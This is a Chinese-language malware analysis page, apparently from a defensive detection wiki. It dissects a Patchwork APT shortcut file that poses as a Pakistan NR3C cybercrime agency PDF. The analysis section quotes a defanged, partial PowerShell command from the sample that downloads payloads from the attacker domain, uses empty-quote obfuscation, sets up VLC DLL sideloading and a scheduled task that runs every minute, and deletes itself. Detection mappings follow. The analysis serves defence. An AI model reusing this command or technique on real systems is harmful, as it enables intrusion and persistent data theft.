---
type: sample-analysis
title: "Windows 2025-09 南亚 Patchwork APT 冒充巴基斯坦国家网警 nr3cgovpk[.]org 恶意 .lnk（空引号切片 + 展示 9_2025.pdf + VLC 侧载 + 分钟级计划任务实样）"
track: "APT攻击"
platform: "Windows"
family: "Patchwork-NR3C-VLCSideload-LNK"
sha256: "2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb"
sample_date: "2025-09-13"
source_pool: "live_malwarebazaar"
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/2f329a1171d2c6b1/2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb.lnk"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb.zip"
parent_page: "[APT] Patchwork（Dropping Elephant）假无人机学术会议LNK与VLC侧载.md"
attack_surface: ["Windows-LNK-PowerShell-Dropper", "Windows-DLL-Sideloading"]
coercion_mechanisms: ["fake-pakistan-nr3c-cybercrime-agency-pdf-lure"]
evasion_techniques: ["powershell-empty-quote-cmdlet-splitting", "edge-icon-pdf-decoy-cover", "vlc-libvlc-dll-sideloading-schtasks-minute"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
---

# Windows 2025-09 南亚 Patchwork APT 冒充巴基斯坦国家网警 nr3cgovpk[.]org 恶意 .lnk（空引号切片 + 展示 9_2025.pdf + VLC 侧载 + 分钟级计划任务实样）

> 归属主线：`APT攻击` | 平台：`Windows` | 家族：`Patchwork-NR3C-VLCSideload-LNK` | 关联事件页：[[[APT] Patchwork（Dropping Elephant）假无人机学术会议LNK与VLC侧载]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb` |
| **归档 SHA-256（MalwareBazaar）** | `2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb` |
| **原始样本名 / 格式 / 体积** | `2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb` / `lnk` / `3,292` bytes |
| **捕获时间 / 家族标签** | `2025-09-13` / `Patchwork` |
| **本地解压样本路径（永久留存）** | [2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/2f329a1171d2c6b1/2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb.lnk) |
| **本地原始加密归档（永久留存）** | [2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb.zip) |

## 2. 核心逆向发现与攻击手法剖析

2025-09-13 捕获的 **南亚定向组织 `Patchwork`（Dropping Elephant）最新巴基斯坦定向鱼叉 LNK 实样**（3,292 字节，保留构建机名 `desktop-4f6tsvl` 与 SID，与第 44 波冒充巴内阁 `cabinetdivisionpakgov[.]org` 样本 `79192cba` 同属一套持续迭代的自动化 LNK 武器工厂）。样本此次冒充**巴基斯坦国家网络犯罪响应中心（NR3C，`nr3cgovpk[.]org`）**，将快捷方式图标伪装为 Edge PDF 图标，通过空单引号切片混淆（`iw''r`、`s''ap''s`、`r''e''n`、`c''p''i`、`&(g''cm sch*)`、`e''r''a''s''e`）并行完成四步操作：（1）下载并立即打开真诱饵文档 `9_2025.pdf` 麻痹受害者；（2）下载无后缀载荷 `lama`/`lake` 并就地重命名为 `C:\Windows\Tasks\vlc.exe` 与 **`libvlc.dll`** 实施白加黑侧载；（3）注册每分钟执行一次的计划任务 **`WindowsErrorReport`** 持久化；（4）复制真 PDF 至当前目录并抹除恶意 `.lnk` 自身实现“狸猫换太子”！

### 实测字节级取证证据
- 空引号切片 + NR3C 域名 + 狸猫换太子全链铁证：`iw''r $a//nr3cgovpk[.]org/download/fetch/... -OutFile $b\Public\9_2025[.]pdf; s''ap''s ...; r''e''n ... vlc[.]exe / libvlc[.]dll; &(g''cm sch*) /c''r''e''a''t''e /S''c minute /''t''n WindowsErrorReport /t''r $c\Tasks\vlc /f; e''r''a''s''e *d?[.]?n?`。

## 3. 端到端诱骗与执行链条

冒充巴基斯坦网警机构发送伪 PDF 图标 `.lnk` -> 双击静默打开真 `9_2025.pdf` 掩人耳目并抹除自身 -> 在 `C:\Windows\Tasks` 落地 `vlc.exe`+`libvlc.dll` 并建分钟级 `WindowsErrorReport` 任务持续窃密。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 针对 `.lnk` 命令行清洗空引号 `''` 后 100% 命中 `iwr` + `schtasks /create /sc minute` + 落地 `C:\Windows\Tasks\vlc.exe`；`HSDR` 阻断从 `C:\Windows\Tasks` 运行白程序加载同目录未签名 `libvlc.dll`。
